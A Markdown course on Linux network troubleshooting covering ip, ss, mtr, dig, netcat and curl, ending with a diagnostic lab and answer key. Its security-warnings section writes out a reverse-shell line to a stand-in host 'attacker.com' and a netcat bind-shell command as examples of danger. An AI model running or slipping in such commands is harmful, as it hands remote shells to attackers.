# Linux Network Troubleshooting: Complete Guide

## Table of Contents
- [Course Overview](#course-overview)
- [Section 1: Fundamentals & Modern Commands](#section-1-fundamentals--modern-commands)
- [Section 2: IP Configuration Diagnosis](#section-2-ip-configuration-diagnosis)
- [Section 3: Port & Service Troubleshooting](#section-3-port--service-troubleshooting)
- [Section 4: DNS Diagnosis](#section-4-dns-diagnosis)
- [Section 5: Network Performance & Latency](#section-5-network-performance--latency)
- [Section 6: HTTP & Application Layer](#section-6-http--application-layer)
- [Section 7: Common Pitfalls & Security](#section-7-common-pitfalls--security)
- [Final Lab: Real-World Problem](#final-lab-real-world-problem)

---

## Course Overview

This course teaches you to **diagnose network problems systematically** by following the OSI model layers, rather than memorizing commands. You'll learn:

✓ Modern Linux networking commands (ip, ss, mtr, dig, curl)
✓ Methodical troubleshooting frameworks
✓ How to interpret output and identify root causes
✓ Real-world diagnostic scenarios
✓ Security best practices

**Prerequisites:**
- Basic Linux shell knowledge
- Understanding of TCP/IP basics
- Access to a Linux system (Ubuntu 20+, CentOS 8+, or Debian)

---

# Section 1: Fundamentals & Modern Commands

## Why Modern Commands Matter

Since 2009, several networking commands have been **deprecated** but still widely used. Modern replacements are faster, more maintainable, and support IPv6 natively.

### Deprecated vs Modern Commands

| Old Command | Modern Replacement | Why Upgrade |
|------------|-------------------|-------------|
| `ifconfig` | `ip addr` | More complete, scriptable, actively maintained |
| `route` | `ip route` | Unified syntax, IPv6 native, consistent with `ip` family |
| `netstat` | `ss` | 10x faster, powerful filtering, better performance |
| `traceroute` | `mtr` | Real-time stats, continuous monitoring, loss detection |
| `nslookup` | `dig` | Parsable output, advanced options, full DNS trace |

## CLI Explanation: The `ip` Command Family

The `ip` command is the **unified interface** for managing:
- IP addresses
- Interfaces
- Routing tables
- ARP entries
- Neighbors

### Basic Syntax
```bash
ip [OBJECT] [COMMAND] [OPTIONS]
```

**Common objects:** `addr` (addresses), `link` (interfaces), `route` (routing), `neigh` (ARP)

### Examples

#### View All Network Interfaces and Addresses
```bash
ip addr show
# or shorthand:
ip a
```

**Output Interpretation:**
```
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536
    inet 127.0.0.1/8 scope host lo

2: eth0: <BROADCAST,RUNNING,MULTICAST> mtu 1500
    inet 192.168.1.100/24 brd 192.168.1.255 scope global eth0
    inet6 fe80::1/64 scope link
```

- `lo` = loopback (always present)
- `eth0` = ethernet interface (your main connection)
- `inet` = IPv4 address with CIDR notation (/24 = 255.255.255.0)
- `UP, RUNNING` = interface is active

#### Display Only Active Interfaces
```bash
ip link show up
```

#### View Full Routing Table
```bash
ip route show
# or shorthand:
ip r
```

**Output Interpretation:**
```
default via 192.168.1.1 dev eth0   # Default gateway for all traffic
192.168.1.0/24 dev eth0 proto kernel scope link src 192.168.1.100   # Local network
```

- First line = default gateway (where packets go if no specific route)
- Second line = local network directly connected via eth0

#### Resolve MAC Addresses (ARP)
```bash
ip neigh show
# or shorthand:
ip n
```

**Output Interpretation:**
```
192.168.1.1 dev eth0 lladdr 00:11:22:33:44:55 STALE   # Gateway's MAC address
192.168.1.50 dev eth0 lladdr aa:bb:cc:dd:ee:ff REACHABLE   # Peer's MAC
```

#### View Interface Statistics
```bash
ip -s link show eth0
```

**Key Metrics:**
- `RX bytes` = data received
- `TX bytes` = data sent
- `RX errors`, `TX errors` = corruption (should be 0)
- `RX dropped`, `TX dropped` = lost packets (should be 0)

---

# Section 2: IP Configuration Diagnosis

## When You Can't Reach a Remote Host

**Symptom:** `ping <remote-ip>` times out, SSH connection refused, general unreachability

### Step 1: Verify Your Own IP Configuration

**CLI:** `ip addr show`

```bash
$ ip addr show
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536
    inet 127.0.0.1/8 scope host lo

2: eth0: <BROADCAST,RUNNING,MULTICAST> mtu 1500
    inet 192.168.1.100/24 brd 192.168.1.255 scope global eth0
```

**What to Check:**
- ✓ Does eth0 (or your main interface) have an IP? (inet 192.168.1.100)
- ✓ Is it UP and RUNNING? (flags show these states)
- ✓ Are you in the same subnet as the target? (192.168.1.100/24 can reach 192.168.1.0-255)

**Example Problem:**
```bash
eth0: <BROADCAST,MULTICAST>   # Missing UP or RUNNING
inet 169.254.x.x               # Link-local address (DHCP failed)
```

**Fix:** Interface isn't configured or DHCP failed. Bring it up:
```bash
sudo ip link set eth0 up
sudo dhclient eth0
```

---

### Step 2: Check Your Default Gateway

**CLI:** `ip route show default`

```bash
$ ip route show default
default via 192.168.1.1 dev eth0
```

**What to Check:**
- ✓ Is there a default gateway? (should be your router)
- ✓ Is it pointing to the right device? (eth0, not wlan0 if you use ethernet)

**Example Problem:**
```bash
$ ip route show default
# (empty output)
```

**Fix:** Add a default gateway:
```bash
sudo ip route add default via 192.168.1.1 dev eth0
```

---

### Step 3: Test the Gateway Itself

**CLI:** `ping -c 3 <gateway-ip>`

```bash
$ ping -c 3 192.168.1.1
PING 192.168.1.1 (192.168.1.1) 56(84) bytes of data.
64 bytes from 192.168.1.1: icmp_seq=1 ttl=64 time=2.34 ms
64 bytes from 192.168.1.1: icmp_seq=2 ttl=64 time=1.98 ms
64 bytes from 192.168.1.1: icmp_seq=3 ttl=64 time=2.11 ms

--- 192.168.1.1 statistics ---
3 packets transmitted, 3 received, 0% packet loss, time 2004ms
rtt min/avg/max/stddev = 1.98/2.14/2.34/0.16 ms
```

**What to Check:**
- ✓ `0% packet loss` = gateway is reachable
- ✓ `time ~2ms` = reasonable latency for local network

**Example Problem:**
```bash
ping: sendto: No route to host
# or timeout (no response)
```

**Cause:** Cable disconnected, switch issue, or VLAN misconfiguration. Check physical connection.

---

### Step 4: Check Route to Specific Destination

**CLI:** `ip route get <destination-ip>`

```bash
$ ip route get 8.8.8.8
8.8.8.8 via 192.168.1.1 dev eth0 src 192.168.1.100 uid 1000
```

**Interpretation:**
- `via 192.168.1.1` = packets will be sent to gateway
- `dev eth0` = through ethernet interface
- `src 192.168.1.100` = your source IP

**Example Problem:**
```bash
$ ip route get 10.0.0.5
unreachable
```

**Cause:** No route exists to reach this IP. Network might be isolated or subnet is blocked.

---

### Step 5: Trace the Full Path (MTR)

**CLI:** `mtr -r -c 10 <destination-ip>`

```bash
$ mtr -r -c 10 8.8.8.8
Start: 2025-04-28T15:30:42+0000
HOST: myhost                Loss%   Snt   Last   Avg  Best  Wrst StDev
  1.|-- 192.168.1.1          0.0%    10    2.3   2.2   2.1   2.5   0.1
  2.|-- isp-gateway.com      0.0%    10   15.4  15.1  14.9  15.8   0.3
  3.|-- core-router-1.com    0.0%    10   25.6  25.4  25.1  26.2   0.4
  4.|-- 8.8.8.8              0.0%    10   30.2  30.1  29.8  30.9   0.5
```

**What to Check:**
- ✓ `Loss% = 0%` on all hops = no packet loss
- ✓ `Avg` increases gradually = normal latency progression
- ✓ Latency jumps at a hop = bottleneck there

**Example Problem:**
```bash
  3.|-- isp-core-1.com      45.0%   10  120.5 110.2 98.3 250.1  45.6
  4.|-- isp-core-2.com      42.0%   10  200.1 195.3 180.2 340.1 65.2
```

**Cause:** High loss % and latency at hop 3-4 = ISP backbone congestion. Try again later or contact ISP.

---

# Section 3: Port & Service Troubleshooting

## When a Service Port Doesn't Respond

**Symptom:** SSH timeout, HTTP 502, database connection refused

### Step 1: Test the Port with Netcat

**CLI:** `nc -zv <target-ip> <port>`

- `-z` = zero I/O (don't send data, just check if port opens)
- `-v` = verbose (show result)

```bash
$ nc -zv 192.168.1.100 22
Connection to 192.168.1.100 22 port [tcp/ssh] succeeded!
```

**Success Output:** "succeeded!" = port is open and listening

```bash
$ nc -zv 192.168.1.100 22
nc: connect to 192.168.1.100 port 22 (tcp) failed: Connection refused
```

**Failure Output:** "Connection refused" = port isn't listening (service stopped or wrong port)

```bash
$ nc -zv 192.168.1.100 22
^C
# timeout after 30 seconds
```

**Timeout:** Firewall is blocking (port is not open to you)

---

### Step 2: Check if Service is Listening (On the Server)

**CLI:** `ss -tlnp | grep <port>`

- `-t` = TCP sockets
- `-l` = listening sockets only
- `-n` = show numbers (not names, faster)
- `-p` = show process name/PID

```bash
$ ss -tlnp | grep :22
LISTEN 0 128 0.0.0.0:22 *:* users:(("sshd",pid=1234,fd=3))
```

**Interpretation:**
- `LISTEN` = service is listening
- `0.0.0.0:22` = listening on all interfaces, port 22 ✓
- `users:(("sshd",pid=1234))` = sshd process owns it

**Example Problem:**
```bash
$ ss -tlnp | grep :22
LISTEN 0 128 127.0.0.1:22 *:* users:(("sshd",pid=1234,fd=3))
#                ↑
#         Only listening on localhost!
```

**Cause:** SSH configured to listen only on loopback. Fix in `/etc/ssh/sshd_config`:
```bash
ListenAddress 0.0.0.0  # or specific IP
```

**Example Problem:**
```bash
$ ss -tlnp | grep :22
# (no output)
```

**Cause:** Service isn't running. Start it:
```bash
sudo systemctl start ssh
sudo systemctl status ssh
```

---

### Step 3: Check Host Firewall Rules

**CLI:** `sudo iptables -L -n -v | grep -E "22|ssh"`

```bash
$ sudo iptables -L -n -v
Chain INPUT (policy ACCEPT 0 packets, 0 bytes)
 pkts bytes target     prot opt in     out     source               destination
   15  1080 ACCEPT     tcp  --  eth0   *       0.0.0.0/0            0.0.0.0/0        tcp dpt:22
```

**Interpretation:**
- `ACCEPT tcp dpt:22` = traffic to port 22 is allowed ✓
- `DROP` or `REJECT` = traffic to port 22 is blocked ✗

**Using nftables (modern firewall):**
```bash
sudo nft list ruleset | grep -E "22|ssh"
```

**Using UFW (Ubuntu default):**
```bash
$ sudo ufw status verbose
Status: active
To                         Action      From
--                         ------      ----
22/tcp                     ALLOW       Anywhere
```

✓ `ALLOW` = port is permitted
✗ `DENY` = port is blocked

**Fix: Allow SSH on UFW**
```bash
sudo ufw allow 22/tcp
sudo ufw enable
```

---

### Step 4: Test Locally (On the Server)

**CLI:** `nc -zv 127.0.0.1 <port>`

```bash
$ nc -zv 127.0.0.1 22
Connection to 127.0.0.1 22 port [tcp/ssh] succeeded!
```

**Logic:**
- Succeeds locally but fails remotely = **firewall or routing issue**
- Fails locally = **service problem**

---

### Understanding Common Port Status

**Reference Table:**

| Status | Meaning | Root Cause |
|--------|---------|-----------|
| `Connection succeeded` | Port open | Service running, responding normally ✓ |
| `Connection refused` | Port closed | Service stopped or not listening |
| `Timeout` | Port not responding | Firewall blocking, or TCP timeout |
| `LISTEN 0.0.0.0:PORT` | Service listening | Available on all IPs ✓ |
| `LISTEN 127.0.0.1:PORT` | Service listening local only | Restricted to localhost |
| `ESTABLISHED` | Active connection | Two-way conversation in progress |
| `TIME_WAIT` | Connection closing | Normal socket cleanup (waits 60s) |

---

# Section 4: DNS Diagnosis

## When Domain Names Don't Resolve

**Symptom:** `ping google.com` fails, but `ping 8.8.8.8` works, browser shows "Cannot find server"

### Step 1: Test DNS Resolution

**CLI:** `dig <domain> +short`

```bash
$ dig google.com +short
142.250.185.46
```

✓ Returns an IP = DNS is working

```bash
$ dig google.com +short
# (no output)
```

✗ No output = DNS resolution failed

```bash
$ dig google.com +short
; <<>> DiG 9.16.1-Ubuntu <<>> google.com +short
; (1 server found)
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: SERVFAIL, id: 12345
```

✗ `SERVFAIL` = nameserver returned an error

---

### Step 2: Check Your DNS Configuration

**CLI:** `cat /etc/resolv.conf`

```bash
$ cat /etc/resolv.conf
nameserver 192.168.1.1
nameserver 8.8.8.8
```

**What to Check:**
- ✓ At least one nameserver is listed
- ✓ IPs are reachable (should be your ISP's DNS or public DNS)

**Example Problem (systemd-resolved):**
```bash
$ cat /etc/resolv.conf
nameserver 127.0.0.53
options edns0 trust-ad
```

This means DNS is handled by **systemd-resolved** (local cache). Check its status:
```bash
systemctl status systemd-resolved
resolvectl status
```

---

### Step 3: Test with a Public DNS

**CLI:** `dig @<dns-server> <domain> +short`

```bash
# Test with Google DNS
$ dig @8.8.8.8 google.com +short
142.250.185.46

# Test with Cloudflare DNS
$ dig @1.1.1.1 google.com +short
142.250.185.46
```

**Logic:**
- Works with public DNS but not local = **your DNS server is broken**
- Works with both = **problem is elsewhere (cache, TTL)**

---

### Step 4: Test DNS Server Connectivity

**CLI:** `nc -zvu 192.168.1.1 53`

- `-u` = UDP (DNS uses UDP port 53)
- `-v` = verbose

```bash
$ nc -zvu 192.168.1.1 53
Connection to 192.168.1.1 53 port [udp/domain] succeeded!
```

✓ UDP port 53 is reachable

```bash
$ nc -zvu 192.168.1.1 53
nc: connect to 192.168.1.1 port 53 (udp) failed: Connection refused
```

✗ DNS server isn't responding

---

### Step 5: Flush DNS Cache (if applicable)

**CLI:** `resolvectl flush-caches` (systemd-resolved) or `systemctl restart systemd-resolved`

```bash
$ sudo resolvectl flush-caches
Flushed all cache.

# Verify cache stats
$ resolvectl statistics
Current Transactions: 0
  Cache Hits: 0
  Cache Misses: 0
  DNSSEC Secure: 0
```

---

### Advanced: Full DNS Trace

**CLI:** `dig <domain> +trace`

```bash
$ dig google.com +trace
.                        3600000 IN  NS  a.root-servers.net.
.                        3600000 IN  NS  b.root-servers.net.
...
com.                     172800  IN  NS  a.gtld-servers.net.
...
google.com.              300     IN  NS  ns1.google.com.
google.com.              300     IN  A   142.250.185.46
```

**Interpretation:**
- Shows full delegation chain: root → TLD → authoritative
- Identifies which level is failing

---

# Section 5: Network Performance & Latency

## When the Network is Slow

**Symptom:** Pages load slowly, SSH feels sluggish, transfers are slow

### Step 1: Measure Latency with MTR

**CLI:** `mtr -r -c 20 <destination>`

- `-r` = report mode (show results and exit)
- `-c 20` = send 20 packets

```bash
$ mtr -r -c 20 8.8.8.8
Start: 2025-04-28T15:40:00+0000
HOST: myhost                Loss%   Snt   Last   Avg  Best  Wrst StDev
  1.|-- 192.168.1.1          0.0%    20    2.1   2.2   2.0   2.8   0.2
  2.|-- isp-gw.com           0.0%    20   15.2  15.3  14.8  16.1   0.4
  3.|-- 8.8.8.8              0.0%    20   30.5  30.2  29.8  31.2   0.5
```

**What to Check:**
- `Loss%` = should be 0% (packet loss = retransmissions)
- `Avg` = average latency (local 2ms, internet 30-50ms normal)
- `StDev` = standard deviation (high = unstable connection)

**Healthy Profile:**
- Loss% = 0%
- Avg = 2-5ms (local), 20-100ms (internet)
- StDev < 2ms (stable)

**Example Problem:**
```bash
  3.|-- problematic-isp.com  15.0%   20  150.2 145.3 120.1 250.5  45.2
```

**Analysis:**
- 15% packet loss = serious problem (normal TCP should retry)
- Avg 145ms on local link = bottleneck
- StDev 45ms = very unstable

**Action:** Contact ISP or investigate local network congestion

---

### Step 2: Test Bandwidth

**CLI:** `iperf3 -c <server> -t 30`

Requires iperf3 running on server: `iperf3 -s`

```bash
$ iperf3 -c 192.168.1.50 -t 30
Connecting to host 192.168.1.50, port 5201
[  5] local 192.168.1.100 port 51234 connected to 192.168.1.50 port 5201
[ ID] Interval           Transfer     Bitrate
[  5]   0.00-30.00  sec   750 MBytes   210 Mbps
```

**Interpretation:**
- `210 Mbps` = throughput (should be close to link capacity)
- Gigabit ethernet = expect 900-950 Mbps
- Fast ethernet = expect 90-100 Mbps
- WiFi = typically 20-150 Mbps

**Example Problem:**
```bash
[  5]   0.00-30.00  sec   45 MBytes   12 Mbps
# (on gigabit link = only 12 Mbps)
```

**Cause:** Congestion, bad cable, or hardware issue

---

### Step 3: Monitor Real-Time Traffic

**CLI:** `sudo iftop -i eth0`

Shows live traffic per connection (requires sudo)

```
eth0                          849b   756b   2.1kb
192.168.1.100 ↔ 8.8.8.8       300b   200b   1.2kb
192.168.1.100 ↔ 1.1.1.1       400b   400b   2.3kb
```

- `↔` = bidirectional traffic
- Numbers = bytes/sec in real time
- Top of screen = total interface traffic

**Alternative (faster, no sudo required):**
```bash
watch -n1 'ip -s link show eth0'
```

---

### Step 4: Check Interface Statistics

**CLI:** `ip -s link show eth0`

```bash
$ ip -s link show eth0
2: eth0: <BROADCAST,RUNNING,MULTICAST> mtu 1500
    link/ether 08:00:27:b0:33:2e brd ff:ff:ff:ff:ff:ff
    RX:  bytes packets errors dropped overrun mcast
         9348753 10213   0      0       0     0
    TX:  bytes packets errors dropped overrun mcast
         2830441  5024   0      0       0     0
```

**What to Check:**
- `RX/TX errors` = should be 0 (corruption)
- `dropped` = should be 0 (buffer overflow)
- `overrun` = should be 0 (NIC too slow)

**Example Problem:**
```bash
RX: errors 125, dropped 0, overrun 45
```

**Cause:** Physical layer issues (bad cable, EMI), NIC buffer too small

**Fix:**
```bash
# Increase RX buffer
sudo ethtool -G eth0 rx 4096

# Reduce MTU if packets are fragmented
sudo ip link set eth0 mtu 1400
```

---

# Section 6: HTTP & Application Layer

## When Web Services Fail

**Symptom:** Website unreachable, API returns 502/503/504, HTTPS timeout

### Step 1: Test Basic Connectivity

**CLI:** `curl -I <url>`

- `-I` = headers only (don't download body)

```bash
$ curl -I https://example.com
HTTP/2 200
content-type: text/html; charset=UTF-8
content-length: 1234
```

✓ `HTTP/2 200` = success

```bash
$ curl -I https://example.com
HTTP/2 502
content-type: text/html
```

✗ `502 Bad Gateway` = upstream server down or unreachable

```bash
$ curl -I https://example.com
curl: (7) Failed to connect to example.com port 443: Connection timed out
```

✗ `Connection timed out` = firewall or network issue

---

### Step 2: Measure Request Timing

**CLI:** `curl -w "timing\n" -I <url>`

```bash
$ curl -w "DNS: %{time_namelookup}s\nConnect: %{time_connect}s\nTLS: %{time_appconnect}s\nFirst byte: %{time_starttransfer}s\nTotal: %{time_total}s\n" -o /dev/null -s https://example.com
DNS: 0.045s
Connect: 0.234s
TLS: 0.456s
First byte: 1.234s
Total: 1.456s
```

**Interpretation:**
- `DNS > 1s` = slow nameserver
- `Connect > 1s` = network latency or server far away
- `TLS > 2s` = slow TLS negotiation
- `First byte > 5s` = backend application slow
- `Total` = perceived user latency

**Benchmark values:**
- DNS < 200ms ✓
- Connect < 200ms ✓
- TLS < 500ms ✓
- First byte < 1s ✓

---

### Step 3: Check HTTP Headers

**CLI:** `curl -v <url> 2>&1 | head -30`

- `-v` = verbose (shows headers and connection details)

```bash
$ curl -v https://example.com 2>&1 | head -30
*   Trying 93.184.216.34:443...
* Connected to example.com (93.184.216.34) port 443 (#0)
* TLS 1.3 (OUT), TLS handshake, Client hello (1):
* TLS 1.3 (IN), TLS handshake, Server hello (2):
* TLS 1.3 (IN), TLS handshake, Encrypted Extensions (8):
* TLS 1.3 (IN), TLS handshake, Certificate (11):
* TLS 1.3 (IN), TLS handshake, Finished (20):
> GET / HTTP/1.1
> Host: example.com
> User-Agent: curl/7.68.0
> Accept: */*
>
< HTTP/1.1 200 OK
< Content-Type: text/html; charset=UTF-8
< Content-Length: 1234
< Cache-Control: max-age=3600
```

**What to Check:**
- `TLS 1.3` = good (TLS 1.2 is acceptable, < 1.2 is vulnerable)
- `HTTP/1.1 200` = success
- `Cache-Control` = caching policy (useful for performance)

---

### Step 4: Test with Different DNS

**CLI:** `curl --resolve <domain>:443:<ip> https://<domain>`

Bypass DNS, force IP:

```bash
$ curl --resolve example.com:443:93.184.216.34 https://example.com -I
HTTP/1.1 200 OK
```

✓ Works with forced IP = DNS resolution is the issue

```bash
$ curl --resolve example.com:443:93.184.216.34 https://example.com -I
curl: (7) Failed to connect to example.com port 443: Connection timed out
```

✗ Still fails = network or server issue

---

# Section 7: Common Pitfalls & Security

## Pitfall 1: "Ping Timeout = Machine is Down"

**Reality:** ICMP is often blocked by firewalls

```bash
$ ping 8.8.8.8
PING 8.8.8.8 (8.8.8.8) 56(84) bytes of data.
^C
(no response)
```

Machine might be fully functional but:
- Firewall blocks ICMP
- Network path filters ICMP
- Host has ICMP disabled

**Fix:** Always test the actual service port, not ICMP:
```bash
nc -zv 8.8.8.8 443    # For HTTPS
dig @8.8.8.8 google.com  # For DNS
```

---

## Pitfall 2: "Port Open = Service Working"

**Reality:** Port open ≠ service healthy

```bash
$ nc -zv 192.168.1.100 80
Connection to 192.168.1.100 80 port [tcp/http] succeeded!

$ curl -I http://192.168.1.100
HTTP/1.1 500 Internal Server Error
```

Port 80 is listening, but application is broken.

**Fix:** Always test the protocol:
```bash
curl -I http://service/health   # Check health endpoint
mysql -h host -u user -e "SELECT 1"   # Test database
```

---

## Pitfall 3: "DNS Works = No DNS Problem"

**Reality:** DNS cache can hide issues

```bash
$ dig google.com +short
142.250.185.46   # Cached result

$ dig @ns-bad.com google.com +short
(timeout)   # Real server is broken, but cache hides it
```

**Fix:** Clear cache and test:
```bash
sudo resolvectl flush-caches
dig google.com +trace   # See full delegation chain
```

---

## Pitfall 4: "traceroute * = Router Down"

**Reality:** `*` just means router doesn't respond to ICMP

```bash
$ mtr example.com
3.|-- router-3.isp.com        * * *
4.|-- router-4.isp.com        0.0% packet loss
```

Router 3 doesn't respond to TTL-exceeded, but traffic flows fine (hop 4 has no loss).

**Fix:** Look at packet loss %, not stars:
```bash
mtr -r -c 20 destination   # Packet loss % is what matters
```

---

## Pitfall 5: "ESTABLISHED = Connection Active"

**Reality:** TCP connection can be half-open (stale)

```bash
ss -tn | grep ESTABLISHED
TCP 192.168.1.100:12345 192.168.1.50:22 ESTABLISHED
```

Connection might have been idle for hours, and the other end is dead.

**Fix:** Check traffic stats:
```bash
ss -ti   # -i shows traffic stats (bytes sent/received)
```

If `Recv-Q` or `Send-Q` > 0, connection has queued data.

---

## Security Warnings

### ⚠️ Dangerous Commands

**Never run these without understanding:**

```bash
# DANGER: tcpdump can execute arbitrary commands with -z
sudo tcpdump -z '/bin/bash -i >& /dev/tcp/attacker.com/4444 0>&1'
# ↑ This gives attacker a shell!

# DANGER: netcat with -e opens a shell
nc -l -p 4444 -e /bin/sh
# ↑ Anyone connecting gets a shell!

# DANGER: nmap on networks you don't own is illegal
nmap -A 10.0.0.0/24   # (only scan your own networks)
```

---

### Tools to Avoid in Production

| Tool | Risk | Alternative |
|------|------|-------------|
| `nmap` | Triggers IDS/IPS alerts | Use provided monitoring |
| `tcpdump` | Captures passwords, tokens | Dedicated capture bastion |
| `netcat -e` | Opens backdoor | SSH access only |
| `iftop` | Needs root, shows all traffic | Use monitoring agents |

**Best Practice:** Install diagnostic tools on a **dedicated bastion host**, not production servers.

---

# Final Lab: Real-World Problem

## Scenario: Support Ticket

Your company has a web application server that suddenly stopped responding to user requests this morning. The server is `web-server-prod.company.local` (IP: `10.20.30.100`).

**Symptoms reported:**
1. Users can't access the application
2. Web team says "our code hasn't changed"
3. They tried restarting the service, but it didn't help
4. SSH to the server times out

**Your task:** Diagnose and identify the root cause using the tools learned in this course.

---

## Lab Setup (Run on Your Machine)

Create a simulated broken environment:

```bash
#!/bin/bash
# Save as lab-setup.sh and run it
# This simulates the broken server for practice

# Scenario: We'll break different things in turn for practice

echo "=== LAB 1: Network Connectivity Issue ==="
echo "Server IP: 10.20.30.100"
echo "Symptom: Cannot ping or SSH"
echo ""
echo "What might be wrong?"
echo "  A) Server has no IP (eth0 down)"
echo "  B) Default gateway missing"
echo "  C) Firewall blocks ICMP"
echo "  D) SSH port not listening"
echo ""
echo "Run these diagnostics in order:"
echo "  1) ip addr show"
echo "  2) ip route show default"
echo "  3) ping -c 3 10.20.30.100"
echo "  4) nc -zv 10.20.30.100 22"
echo "  5) ss -tlnp | grep :22"
echo ""
```

---

## Diagnostic Checklist

Use this checklist to solve the lab:

### Layer 1: Physical & IP Connectivity

- [ ] **Check local IP config**
  ```bash
  ip addr show
  # Is your interface UP? Do you have an IP in the right subnet?
  ```

- [ ] **Check gateway**
  ```bash
  ip route show default
  # Is gateway set?
  ```

- [ ] **Test ICMP to target**
  ```bash
  ping -c 3 10.20.30.100
  # Don't assume timeout = down. Continue to Layer 3.
  ```

### Layer 3: Network Routing

- [ ] **Check route to target**
  ```bash
  ip route get 10.20.30.100
  # Can you reach it? Is there a specific route?
  ```

- [ ] **Trace path**
  ```bash
  mtr -r -c 5 10.20.30.100
  # At which hop does it fail?
  ```

### Layer 4: Transport (TCP)

- [ ] **Test SSH port**
  ```bash
  nc -zv 10.20.30.100 22
  # Success = port open
  # Refused = service down
  # Timeout = firewall
  ```

- [ ] **Test HTTP port (if web server)**
  ```bash
  nc -zv 10.20.30.100 80
  nc -zv 10.20.30.100 443
  ```

### Layer 5+: Application

- [ ] **Connect and check response**
  ```bash
  curl -v http://10.20.30.100
  # What HTTP status?
  ```

- [ ] **Check timing breakdown**
  ```bash
  curl -w "DNS: %{time_namelookup}s\nConnect: %{time_connect}s\nTotal: %{time_total}s\n" \
    -o /dev/null -s http://10.20.30.100
  # Where does latency live?
  ```

---

## Example Solutions

### Scenario A: Interface is Down

**Diagnostic output:**
```bash
$ ip addr show
1: lo: <LOOPBACK,UP,LOWER_UP>
2: eth0: <BROADCAST,MULTICAST>   # Missing UP!
```

**Root cause:** NIC is disabled

**Fix:**
```bash
sudo ip link set eth0 up
sudo dhclient eth0
```

---

### Scenario B: Gateway Missing

**Diagnostic output:**
```bash
$ ip route show default
# (empty)

$ ip route show
10.20.0.0/16 dev eth0 proto kernel scope link
```

**Root cause:** Default gateway not configured

**Fix:**
```bash
sudo ip route add default via 10.20.30.1 dev eth0
```

---

### Scenario C: Firewall Blocks Port

**Diagnostic output:**
```bash
$ ping -c 3 10.20.30.100
PING 10.20.30.100 (10.20.30.100) 56(84) bytes of data.
# (timeout)

$ nc -zv 10.20.30.100 22
nc: connect to 10.20.30.100 port 22 (tcp) failed: Connection timed out
  # timeout (not refused) = firewall

$ ssh -v user@10.20.30.100
# Hangs at "waiting for SSH banner"
```

**Root cause:** Firewall rule blocks port 22

**Fix:**
```bash
# On server
sudo ufw allow 22/tcp
sudo firewall-cmd --add-port=22/tcp

# Or check iptables
sudo iptables -I INPUT -p tcp --dport 22 -j ACCEPT
```

---

### Scenario D: Service Not Running

**Diagnostic output:**
```bash
$ nc -zv 10.20.30.100 22
Connection refused   # (not timeout = port not listening)

$ ss -tlnp | grep :22
# (no output)
```

**Root cause:** SSH daemon crashed or stopped

**Fix:**
```bash
sudo systemctl restart ssh
sudo systemctl status ssh
sudo journalctl -u ssh -n 50   # Check logs
```

---

### Scenario E: DNS Misconfiguration

**Diagnostic output:**
```bash
$ curl -v http://web-server-prod.company.local
curl: (6) Could not resolve host name
# DNS failed

$ dig web-server-prod.company.local +short
# (no output)

$ cat /etc/resolv.conf
# nameserver missing or wrong
```

**Root cause:** DNS resolver misconfigured

**Fix:**
```bash
echo "nameserver 8.8.8.8" | sudo tee /etc/resolv.conf
dig web-server-prod.company.local   # Test
```

---

## Your Lab Task

**Given this output, find the problem:**

```bash
$ ip addr show
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536
    inet 127.0.0.1/8 scope host lo
2: eth0: <BROADCAST,RUNNING,MULTICAST> mtu 1500
    inet 10.20.50.75/24 brd 10.20.50.255 scope global eth0

$ ip route show default
default via 10.20.50.1 dev eth0

$ ping -c 3 10.20.30.100
PING 10.20.30.100 (10.20.30.100) 56(84) bytes of data.
^C
--- 10.20.30.100 statistics ---
3 packets transmitted, 0 received, 100% packet loss, time 2031ms

$ ip route get 10.20.30.100
unreachable

$ nc -zv 10.20.30.100 22
(hangs, then timeout)
```

### Questions:

1. **What is the immediate problem?** (Select one)
   - A) Server is powered off
   - B) SSH service is not running
   - C) No network route exists to reach the server
   - D) Firewall blocks SSH port

2. **Which command told you this?**
   - Your answer: _______________

3. **How would you fix it?**
   - Your answer: _______________

4. **Write the fix command(s):**
   ```bash
   # Your command here
   ```

---

## Answer Key

**Q1: Answer is C** - No network route exists

**Q2:** The command `ip route get 10.20.30.100` returned `unreachable`, proving no route exists to the target subnet.

**Q3:** The server is in subnet 10.20.30.0/24, but your machine is in 10.20.50.0/24. You need a route to the 10.20.30.0 network, or traffic goes to default gateway.

**Q4: Fix:**
```bash
# Option 1: If gateway can route to 10.20.30.0
sudo ip route add 10.20.30.0/24 via 10.20.50.1 dev eth0

# Option 2: Check if gateway is misconfigured
ip route show   # Does default gateway exist?
```

**After fix:**
```bash
$ nc -zv 10.20.30.100 22
Connection to 10.20.30.100 22 port [tcp/ssh] succeeded!
# ✓ Problem solved!
```

---

## Key Takeaways

1. **Follow the OSI model:** Physical → IP → TCP → Application
2. **Test each layer:** Don't jump to conclusions from one command
3. **Ping is unreliable:** Use actual service ports
4. **Port open ≠ Service working:** Always test the protocol
5. **Timeouts ≠ Down:** Could be firewall, routing, or slow response
6. **Document everything:** Save commands and outputs for post-mortems

---

## Next Steps

- Set up a **home lab** with VirtualBox/KVM to practice
- Simulate failures: disable NIC, block port, stop service
- Practice the diagnostic flow until it becomes muscle memory
- Join community channels (forums, Discord) to discuss real incidents
- Read system logs (`journalctl`, `/var/log/syslog`) alongside diagnostics

---

## Resources

- **Linux networking:** `man ip`, `man ss`, `man curl`, `man dig`
- **Practice tools:** `iperf3`, `mtr`, `netcat`, `tcpdump`, `wireshark`
- **Monitoring:** Prometheus, Grafana, Elastic Stack
- **Security:** UFW (Ubuntu), firewalld (RHEL), iptables (advanced)

---

**Happy troubleshooting! Remember: The network is down, but the cause is always somewhere on the OSI stack.** 🚀
